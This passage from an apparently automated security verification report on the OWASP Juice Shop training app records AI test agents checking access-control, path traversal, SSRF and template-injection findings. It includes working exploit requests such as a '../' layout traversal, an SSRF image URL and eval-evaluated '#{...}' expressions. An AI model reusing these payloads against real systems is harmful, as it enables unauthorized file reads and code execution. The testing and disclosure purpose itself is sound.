**Why not confirmed:** Agent's assessment: The finding claims POST /api/PrivacyRequests accepts a body UserId without appendUserId, letting an attacker create a privacy request for a victim.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The finding claims POST /api/PrivacyRequests accepts a body UserId without appendUserId, letting an attacker create a privacy request for a victim.

Cross-run key `server.ts|CWE-639` · [test details](#details-t-126)

<a id="t-127"></a>
#### 🟨 T-127 · Security answer creation accepts caller-chosen UserId — server.ts:538

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-639 · access control | clear | 2026-12-22 23:31 UTC | [F-127](../assessment/appsec-assessment-juice-shop-standard.html#t-127) |

**Why not confirmed:** Agent's assessment: The plan required testing account-1 creating a SecurityAnswer bound to account-2's UserId (the actual IDOR scenario), then having account-2 attempt a change and the owner re-read.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 8 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| **9** | `POST /api/SecurityAnswers` | account-1 | 400, 94 bytes |
| **10** | `POST /api/SecurityAnswers` | account-1 | 400, 94 bytes |
| **11** | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-127-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 9** (owner creates the record) · `POST /api/SecurityAnswers` as account-1 → 400, 94 bytes

```http
POST /api/SecurityAnswers HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"UserId":2,"SecurityQuestionId":1,"answer":"vrf370013cd638907ce"}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"message":"Validation error","errors":[{"field":"UserId","message":"UserId must be unique"}]}
```

**Normal request · step 10** (owner creates the record) · `POST /api/SecurityAnswers` as account-1 → 400, 94 bytes

```http
POST /api/SecurityAnswers HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"UserId":2,"SecurityQuestionId":2,"answer":"vrf370013cd638907ce"}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"message":"Validation error","errors":[{"field":"UserId","message":"UserId must be unique"}]}
```

**Step 11** · `GET /rest/user/whoami` as account-2 → 200, 121 bytes

```http
GET /rest/user/whoami HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"user":{"id":3,"email":"bender@juice-sh.op","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg"}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/SecurityAnswers` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The plan required testing account-1 creating a SecurityAnswer bound to account-2's UserId (the actual IDOR scenario), then having account-2 attempt a change and the owner re-read.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/SecurityAnswers

the agent said: "POST /api/SecurityAnswers accepts a caller-chosen UserId in the body without checking it matches the authenticated caller, allowing account-1 to bind a security answer to account-2's UserId."
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-127-poc.har` · [test details](#details-t-127)

<a id="t-128"></a>
#### 🟨 T-128 · Any authenticated user can create products — server.ts:399

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-862 · access control | clear | 2026-12-22 23:33 UTC | [F-128](../assessment/appsec-assessment-juice-shop-standard.html#t-128) |

**Why not confirmed:** No proof: the agent's confirmation failed the proof check: declare an access-control plan using an operator-supplied test resource.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **8** | `POST /api/Products` | account-1 | 201, 254 bytes |
| **11** | `POST /api/Products` | anonymous | 401, 972 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-128-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 8, which is not an exact quote from its recorded answer.

```text
Test agent's account: A non-admin, normal logged-in account (account-1) was able to create a new product via POST /api/Products, which should be restricted to admins. An unauthenticated request to the same endpoint was rejected, confirming only login status is checked, not role.
```

**Attack · step 8** · `POST /api/Products` as account-1 → 201, 254 bytes

```text
Test agent: Authenticated normal user creates a product
```

```http
POST /api/Products HTTP/1.1

{"name":"vrf081e7c61-product","price":1,"description":"vrf081e7c61"}

HTTP/1.1 201 Created
location: /api/Products/59
content-type: application/json; charset=utf-8
```

**Control · step 11** · `POST /api/Products` as anonymous → 401, 972 bytes

```text
Test agent: Unauthenticated request to same route rejected
```

```http
POST /api/Products HTTP/1.1

{"name":"vrf081e7c61-anon","price":1,"description":"vrf081e7c61-anon"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

UnauthorizedError: No Authorization header was found
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's confirmation failed the proof check: declare an access-control plan using an operator-supplied test resource.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: proof step 2 is not an answered http_request; the answered requests are steps 8
verdict not accepted: a confirmed verdict must cite at least two steps in proof_steps
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-128-poc.har` · [test details](#details-t-128)

<a id="t-132"></a>
#### 🟨 T-132 · Address update lacks ownership check — server.ts:480

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-639 · access control | needs-attention | 2026-12-22 23:38 UTC | [F-132](../assessment/appsec-assessment-juice-shop-standard.html#t-132) |

**Why not confirmed:** No proof: the agent's confirmation failed the proof check: the owner's next read after the change does not show the second marker.

- **Limits:** The evidence does not establish a conclusive result for this finding.
- **Deviation:** the owner created its own test resource with POST /api/Addresss, a route the assessment names for this resource outside this finding (VER-043).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /api/Addresss` | account-1 | 201, 244 bytes |
| 3 | `GET /api/Addresss/7` | account-1 | 200, 244 bytes |
| 5 | `GET /api/Addresss/7` | account-1 | 200, 244 bytes |
| **8** | `POST /api/Addresss` | account-1 | 201, 261 bytes |
| **9** | `GET /api/Addresss/8` | account-1 | 200, 261 bytes |
| **10** | `PUT /api/Addresss/8` | account-2 | 200, 261 bytes |
| **11** | `GET /api/Addresss/8` | account-1 | 400, 56 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-132-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 8, which is not an exact quote from its recorded answer; the excerpt of step 9, which is not an exact quote from its recorded answer; the excerpt of step 10, which is not an exact quote from its recorded answer; the outcome role of step 11, since the verdict is inconclusive; shown as an attack; mark 1, which is not in the answer shown of step 10; mark 2, which is not in the answer shown of step 10.

```text
Test agent's account: An authenticated user (account-2) sent PUT /api/Addresss/8 targeting another user's (account-1) address record by ID, including only a streetAddress field. The server, lacking an ownership check, both updated the victim's record and reassigned UserId to the attacker (3), despite the attacker never specifying UserId in the request.
```

**Normal request · step 8** · `POST /api/Addresss` as account-1 → 201, 261 bytes

```text
Test agent: Owner (account-1) creates a test address
```

```http
POST /api/Addresss HTTP/1.1

{"streetAddress":"vrfc4067feab791b306","city":"Testville","zipCode":"12345","country":"US"}

HTTP/1.1 201 Created
location: /api/Addresss/8
content-type: application/json; charset=utf-8
```

**Normal request · step 9** · `GET /api/Addresss/8` as account-1 → 200, 261 bytes

```text
Test agent: Owner reads back the address, confirming ownership
```

```http
GET /api/Addresss/8 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 10** · `PUT /api/Addresss/8` as account-2 → 200, 261 bytes

```text
Test agent: Attacker (account-2) PUTs the victim's address id, no UserId specified
```

```http
PUT /api/Addresss/8 HTTP/1.1

{"streetAddress":"vrfc4067fea192d651f"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 11** · `GET /api/Addresss/8` as account-1 → 400, 56 bytes

```text
Test agent: Owner's subsequent access to the record is blocked/altered, confirming reassignment
```

```http
GET /api/Addresss/8 HTTP/1.1

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"status":"error","data":"Malicious activity detected."}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Addresss/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 7 HTTP responses. Request entries without a recorded response: 2.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's confirmation failed the proof check: the owner's next read after the change does not show the second marker.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Addresss/:id

the agent said: "PUT /api/Addresss/:id lacks ownership check, allowing one user to reassign another's address record to themselves."
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-132-poc.har` · [test details](#details-t-132)

### Path traversal

<a id="t-040"></a>
#### 🟥 T-040 · Layout path traversal in data erasure rendering — routes/dataErasure.ts:107

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | **🟠 High → 🔴 Critical** | CWE-22 · path traversal | not-reviewed | 2026-12-22 23:45 UTC | [F-040](../assessment/appsec-assessment-juice-shop-standard.html#t-040) |

**What the test showed:** Path traversal, because the answer holds the content of the operator's marker file.

- ✓ **Why this proves it:** The answer holds the content of the operator's marker file, which the request must not be able to read.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /dataerasure` | account-1 | 500, 1339 bytes |
| **3** | `POST /dataerasure` | account-1 | 200, 38 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-040-531ece7da9a60584-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 3, which is not an exact quote from its recorded answer; mark 1, which is not in the URL-decoded request of step 3.

```text
Test agent's account: An authenticated attacker gains arbitrary file read on the server: by sending a traversal path in the 'layout' field of the /dataerasure POST, the server resolved the path outside the intended views directory and returned the content of a file outside that directory to the client.
```

**Normal request · step 2** · `POST /dataerasure` as account-1 → 500, 1339 bytes

```text
Test agent: Baseline request to /dataerasure without a working traversal payload
Verifier's observation: marker file not read
```

```http
POST /dataerasure HTTP/1.1

layout=/juice-shop/verifier-marker.txt&email=vrf6376af75@test.com&securityAnswer=vrf6376af75

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8
```

**Outcome · step 3** · `POST /dataerasure` as account-1 → 200, 38 bytes

```text
Test agent: Traversal payload in 'layout' causes server to read file outside views directory
Verifier's observation: marker file read
```

```http
POST /dataerasure HTTP/1.1

layout=../verifier-marker.txt&email=vrf6376af75@test.com&securityAnswer=vrf6376af75

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses.
- **Result** — The response contained the content of the marker file.
- **Verdict** — 🔴 **Verified.**

Cross-run key `routes/dataerasure.ts|CWE-22` · files: `evidence/T-040-531ece7da9a60584-exchanges.json`, `evidence/T-040-531ece7da9a60584-poc.har` · [test details](#details-t-040)

<a id="t-029"></a>
#### 🟦 T-029 · Zip upload entry path check permits traversal writes — routes/fileUpload.ts:34

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-22 · path traversal | needs-attention | 2026-12-22 23:50 UTC | [F-029](../assessment/appsec-assessment-juice-shop-standard.html#t-029) |

Runtime test: no result. Agent's assessment: The sink at fileUpload.ts:34 is only reachable via a multipart/form-data POST to /file-upload where the 'file' field is an actual binary zip attachment (multer-handled) containing a traversal entry such as ../../ftp/legal.md.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /file-upload` | anonymous | 400, 30 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The sink at fileUpload.ts:34 is only reachable via a multipart/form-data POST to /file-upload where the 'file' field is an actual binary zip attachment (multer-handled) containing a traversal entry such as ../../ftp/leg….

Cross-run key `routes/fileupload.ts|CWE-22` · files: `evidence/T-029-poc.har` · [test details](#details-t-029)

<a id="t-041"></a>
#### 🟨 T-041 · FTP file allow-list bypass — routes/fileServer.ts:32

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-22 · path traversal | clear | 2026-12-22 23:40 UTC | [F-041](../assessment/appsec-assessment-juice-shop-standard.html#t-041) |

**Why not confirmed:** Agent's assessment: The finding requires sending a null-byte-poisoned path (e.g.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The finding requires sending a null-byte-poisoned path (e.g.

Cross-run key `routes/fileserver.ts|CWE-22` · [test details](#details-t-041)

<a id="t-042"></a>
#### 🟨 T-042 · Encryption key directory served without file — routes/keyServer.ts:14

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-22 · path traversal | clear | 2026-12-22 23:42 UTC | [F-042](../assessment/appsec-assessment-juice-shop-standard.html#t-042) |

**Why not confirmed:** No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /encryptionkeys/verifier-marker.txt` | anonymous | 404, 1074 bytes |
| **9** | `GET /encryptionkeys/jwt.pub` | anonymous | 200, 248 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-042-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the outcome role of step 9, since the verdict is inconclusive; shown as an attack; the excerpt of step 9, whose answer is withheld or not kept; mark 1, which is not in the answer shown of step 9.

```text
Test agent's account: An unauthenticated request to /encryptionkeys/jwt.pub returned the private key-directory file's contents (RSA public key) with HTTP 200, confirming the handler discloses any file in encryptionkeys/ to any caller without authentication or an allow-list, as described in the finding.
```

**Attack · step 9** · `GET /encryptionkeys/jwt.pub` as anonymous → 200, 248 bytes

```text
Test agent: Unauthenticated GET for a known key-directory file
Verifier's observation: marker file not read
```

```http
GET /encryptionkeys/jwt.pub HTTP/1.1

HTTP/1.1 200 OK

[binary body]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 3.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: declare a hypothesis and cite a reference plus a fresh test attempt
verdict not accepted: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066)
```

</details>

Cross-run key `routes/keyserver.ts|CWE-22` · files: `evidence/T-042-poc.har` · [test details](#details-t-042)

<a id="t-043"></a>
#### 🟨 T-043 · Log directory served without file restriction — routes/logfileServer.ts:14

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-22 · path traversal | clear | 2026-12-22 23:45 UTC | [F-043](../assessment/appsec-assessment-juice-shop-standard.html#t-043) |

**Why not confirmed:** Agent's assessment: Source confirms the handler (routes/logfileServer.ts:14) resolves params.file under logs/ with res.sendFile and no auth check, only blocking filenames containing a literal '/'.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **6** | `GET /support/logs/access.log` | anonymous | 404, 1036 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-043-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 6, which is not an exact quote from its recorded answer.

```text
Test agent's account: The log-serving route is reachable without authentication and attempts to resolve the requested filename under logs/ (404 ENOENT for a non-existent plain file), but the actual path-traversal payload needed to read the marker file could not be sent because the testing tool blocks path segments containing dot-segments or encoded separators, which is exactly how this route's traversal input must be …
```

**Normal request · step 6** · `GET /support/logs/access.log` as anonymous → 404, 1036 bytes

```text
Test agent: Unauthenticated request to log route for a non-existent plain filename
Verifier's observation: marker file not read
```

```http
GET /support/logs/access.log HTTP/1.1

HTTP/1.1 404 Not Found
content-type: text/html; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 3.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: Source confirms the handler (routes/logfileServer.ts:14) resolves params.file under logs/ with res.sendFile and no auth check, only blocking filenames containing a literal '/'.

Cross-run key `routes/logfileserver.ts|CWE-22` · files: `evidence/T-043-poc.har` · [test details](#details-t-043)

<a id="t-028"></a>
#### 🟨 T-028 · Path Traversal

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-22 · path traversal | clear | 2026-12-22 23:49 UTC | [F-028](../assessment/appsec-assessment-juice-shop-standard.html#t-028) |

**Why not confirmed:** Prerequisite not met: the target did not show that The POST / request with layout traversal actually entered the LFR branch (isChallengeEnabled(lfrChallenge) true) rather than falling through to default render ignoring layout.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 5 | `POST /` | account-1 | 200, 9984 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 2.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Prerequisite not met: the target did not show that The POST / request with layout traversal actually entered the LFR branch (isChallengeEnabled(lfrChallenge) true) rather than falling through to default render ignoring layout.

Cross-run key `routes/dataerasure.ts|CWE-22` · files: `evidence/T-028-poc.har` · [test details](#details-t-028)

### Server-Side Request Forgery (SSRF)

<a id="t-050"></a>
#### 🟥 T-050 · Server-side request forgery in profile — routes/profileImageUrlUpload.ts:24

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | 🟠 High, unchanged | CWE-918 · SSRF | not-reviewed | 2026-12-22 23:51 UTC | [F-050](../assessment/appsec-assessment-juice-shop-standard.html#t-050) |

**What the test showed:** Server-side request forgery, because the target called the Verifier's listener at an address the request chose.

- ✓ **Why this proves it:** The Verifier's listener received a request with this finding's marker, so the target called an address the request chose.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered.
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 1 | `POST /profile/image/url` | account-1 | 302, 30 bytes |
| **2** | `POST /profile/image/url` | account-1 | 302, 30 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-050-5ab378ebf4e59fed-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, which is not an exact quote from its recorded answer; the second entry of step 2; mark 1, which is not in the URL-decoded request of step 2; mark 2, which is not in the answer shown of step 2.

```text
Test agent's account: The attacker gains the ability to make the Juice Shop server issue outbound HTTP requests to arbitrary attacker-chosen hosts (SSRF). Step 2 shows the decisive proof: the server accepted an imageUrl pointing at the Verifier's own listener, and the listener recorded the callback.
```

**Normal request · step 1** · `POST /profile/image/url` as account-1 → 302, 30 bytes

```text
Test agent: Prior submission to same endpoint (not decisive, no recorded excerpt)
Verifier's observation: no callback
```

```http
POST /profile/image/url HTTP/1.1

imageUrl=http://127.0.0.1:42759/vrf29c7c637a1c480ea

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Attack · step 2** · `POST /profile/image/url` as account-1 → 302, 30 bytes

```text
Test agent: POST /profile/image/url with imageUrl set to Verifier's marker listener URL
Verifier's observation: callback received
```

```http
POST /profile/image/url HTTP/1.1

imageUrl=http://127.0.0.1:42759/vrfcb2cb9911e0c1fa8

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses.
- **Result** — The target called the Verifier's listener.
- **Verdict** — 🔴 **Verified.**

Cross-run key `routes/profileimageurlupload.ts|CWE-918` · files: `evidence/T-050-5ab378ebf4e59fed-callback-hits.json`, `evidence/T-050-5ab378ebf4e59fed-poc.har` · [test details](#details-t-050)

### Template injection

<a id="t-035"></a>
#### 🟥 T-035 · Input compiled as template source — routes/userProfile.ts:90

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-1336 · injection | not-reviewed | 2026-12-22 23:54 UTC | [F-035](../assessment/appsec-assessment-juice-shop-standard.html#t-035) |

**What the test showed:** Template injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 43, 53: 302; baseline input, read with /profile, steps 44, 54: 200; true condition, steps 45, 49, 55, 59: 302, the same answer; true condition, read with /profile, steps 46, 50, 56, 60: its result returned; false condition, steps 47, 51, 57, 61: 302, the same answer; false condition, read with /profile, steps 48, 52, 58, 62: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /profile` | account-1 | 200, 5137 bytes |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5118 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5116 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5118 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 200, 5116 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| 18 | `GET /profile` | account-1 | 200, 5121 bytes |
| 19 | `POST /profile` | account-1 | 302, 30 bytes |
| 20 | `GET /profile` | account-1 | 200, 5119 bytes |
| 21 | `POST /profile` | account-1 | 302, 30 bytes |
| 22 | `GET /profile` | account-1 | 500, 1042 bytes |
| … | 38 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-035-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 53, 54, 55, 56, 57, 58, 59, 60, 61, 62.

```text
Test agent's account: Submitting username=#{8037*1557/*vrf44058c9d*/} caused the profile page to display 12513609 (the evaluated product) instead of the literal string, and #{8037+1557/*vrf44058c9d*/} displayed 9594 (the evaluated sum), proving the server evaluates attacker-supplied expressions as code via eval().
```

**Normal request · step 43** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline profile update with plain username
```

```http
POST /profile HTTP/1.1

username=vrf44058c9d

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 44** · `GET /profile` as account-1 → 200, 5114 bytes

```text
Test agent: Baseline profile read shows normal page
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title>
```

**Attack · step 45** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Submit multiplication expression as username
```

```http
POST /profile HTTP/1.1

username=#{8037*1557/*vrf44058c9d*/}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 46** · `GET /profile` as account-1 → 200, 5126 bytes

```text
Test agent: Profile page shows evaluated product 12513609
Verifier's observation: its result returned
⟦12513609⟧: server-evaluated product of injected expression
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦12513609⟧</p>
```

**Control · step 47** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Submit addition expression as username (false control)
```

```http
POST /profile HTTP/1.1

username=#{8037+1557/*vrf44058c9d*/}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 48** · `GET /profile` as account-1 → 200, 5122 bytes

```text
Test agent: Profile page shows evaluated sum 9594, not 12513609
Verifier's observation: its result returned
⟦9594⟧: server-evaluated sum, confirming distinct true/false classes
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦9594⟧</p>
```

**Attack · step 49** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second multiplication pair, different operands
```

```http
POST /profile HTTP/1.1

username=#{8037*1558/*vrf44058c9d*/}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 50** · `GET /profile` as account-1 → 200, 5126 bytes

```text
Test agent: Profile page shows evaluated product 12521646
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">12521646</p>
```

**Control · step 51** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second addition pair (false control)
```

```http
POST /profile HTTP/1.1

username=#{8037+1558/*vrf44058c9d*/}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 52** · `GET /profile` as account-1 → 200, 5122 bytes

```text
Test agent: Profile page shows evaluated sum 9595
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">9595</p>
```

**Normal request · step 53** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf44058c9d⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 54** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5114 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

